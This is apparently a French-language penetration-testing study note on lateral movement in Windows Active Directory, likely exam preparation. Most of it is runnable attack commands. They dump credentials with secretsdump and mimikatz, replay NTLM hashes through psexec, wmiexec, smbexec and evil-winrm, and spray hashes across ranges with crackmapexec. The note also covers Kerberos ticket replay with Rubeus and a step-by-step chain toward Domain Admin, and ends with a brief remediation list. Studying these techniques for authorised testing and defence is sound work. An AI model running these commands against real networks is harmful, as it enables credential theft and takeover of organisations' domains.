---
technique: "Mouvement latéral & réutilisation de credentials"
os: Windows / AD
categorie: Mouvement latéral
tags: [ad, active-directory, pass-the-hash, lateral-movement, impacket]
---

> [[HOME]] · [[00-Methodologie-AD-Pentest]]
>
> Étape 4 : exécuter du code sur d'autres machines

# Mouvement latéral & réutilisation de credentials

Principe : une fois qu'on a **un credential** (mot de passe, hash NTLM, ou ticket), on l'utilise pour **exécuter sur d'autres machines** du domaine. Souvent on n'a même pas besoin de casser le hash — on le **rejoue** (Pass-the-Hash).

---

## 1. Récupérer des credentials sur une machine
```bash
# Dump à distance (SAM local + LSA + cached) avec un compte admin local
secretsdump.py domaine.local/user:pass@<IP_cible>

# Depuis une session Windows (admin local) — mimikatz
privilege::debug
sekurlsa::logonpasswords        # hashes + mots de passe en mémoire
```
On cherche : hash NTLM de l'**administrateur local** (souvent **réutilisé** sur plein de machines) et des **sessions de comptes privilégiés** ouvertes.

---

## 2. Pass-the-Hash (PtH)
Utiliser le **hash NTLM** directement, sans le mot de passe ni le crack.

```bash
# Exécution de commande / shell
psexec.py   domaine.local/Administrateur@<IP> -hashes :<NThash>
wmiexec.py  domaine.local/Administrateur@<IP> -hashes :<NThash>
smbexec.py  domaine.local/Administrateur@<IP> -hashes :<NThash>

# WinRM
evil-winrm -i <IP> -u Administrateur -H <NThash>

# Spray d'un hash sur tout un range (où suis-je admin ?)
crackmapexec smb <range> -u Administrateur -H <NThash>
#   "Pwn3d!" = tu es admin local sur cette machine
crackmapexec smb <IP> -u Administrateur -H <NThash> -x "whoami"
```

> `psexec` = bruyant mais shell SYSTEM ; `wmiexec` = plus discret ; `evil-winrm` = idéal si le port 5985 est ouvert.

---

## 3. Pass-the-Ticket / Overpass-the-Hash
Rejouer ou forger un **ticket Kerberos** au lieu d'un hash NTLM.
```bash
# Overpass-the-hash : du hash NTLM vers un TGT Kerberos (Rubeus)
Rubeus.exe asktgt /user:admin /rc4:<NThash> /ptt

# Pass-the-ticket : injecter un .kirbi/.ccache volé
export KRB5CCNAME=ticket.ccache
psexec.py -k -no-pass domaine.local/admin@<cible>
```

---

## Le combo gagnant en examen
1. Compromets une machine → `secretsdump` / mimikatz → hash de l'**admin local**.
2. **Spray** ce hash sur le range avec `crackmapexec` → repère les "Pwn3d!".
3. **PtH** sur ces machines → récupère de nouveaux comptes / sessions privilégiées.
4. Répète jusqu'à tomber sur un **Domain Admin** → [[Domain-Dominance]].

## Remédiation
- **LAPS** : mot de passe admin local unique par machine (tue la réutilisation).
- Pas de connexion de comptes Domain Admin sur des postes standards.
- Segmentation / tiering des comptes.
